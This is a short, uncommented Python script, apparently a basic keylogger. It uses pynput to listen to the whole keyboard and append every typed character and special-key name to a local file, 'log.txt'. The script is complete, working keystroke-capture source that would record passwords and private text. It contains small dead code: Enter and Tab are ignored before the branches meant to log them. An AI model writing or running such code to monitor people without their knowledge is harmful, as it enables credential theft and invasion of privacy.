from pynput import keyboard

IGNORE = {
    keyboard.Key.shift,
    keyboard.Key.shift_l,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.alt_gr,
    keyboard.Key.cmd,
    keyboard.Key.cmd_l,
    keyboard.Key.cmd_r,
    keyboard.Key.caps_lock,
    keyboard.Key.num_lock,
    keyboard.Key.scroll_lock,
    keyboard.Key.tab,
    keyboard.Key.esc,
    keyboard.Key.enter,
    keyboard.Key.backspace,
    keyboard.Key.delete,
    keyboard.Key.insert,
    keyboard.Key.home,
    keyboard.Key.end,
    keyboard.Key.page_up,
    keyboard.Key.page_down,
    keyboard.Key.up,
    keyboard.Key.down,
    keyboard.Key.left,
    keyboard.Key.right,
    keyboard.Key.menu,
    keyboard.Key.print_screen,
    keyboard.Key.pause,
    keyboard.Key.f1,
    keyboard.Key.f2,
    keyboard.Key.f3,
    keyboard.Key.f4,
    keyboard.Key.f5,
    keyboard.Key.f6,
    keyboard.Key.f7,
    keyboard.Key.f8,
    keyboard.Key.f9,
    keyboard.Key.f10,
    keyboard.Key.f11,
    keyboard.Key.f12,
}

def onPress(key):
    if key in IGNORE:
        return

    try:
        char = key.char
        if char is not None:
            with open("log.txt", "a", encoding="utf-8") as f:
                f.write(char)
        return
    except AttributeError:
        pass

    with open("log.txt", "a", encoding="utf-8") as f:
        if key == keyboard.Key.space:
            f.write(" ")
        elif key == keyboard.Key.enter:
            f.write("\n")
        elif key == keyboard.Key.tab:
            f.write("\t")
        else:
            f.write(f"[{key}]")

with keyboard.Listener(on_press=onPress) as listener:
    listener.join()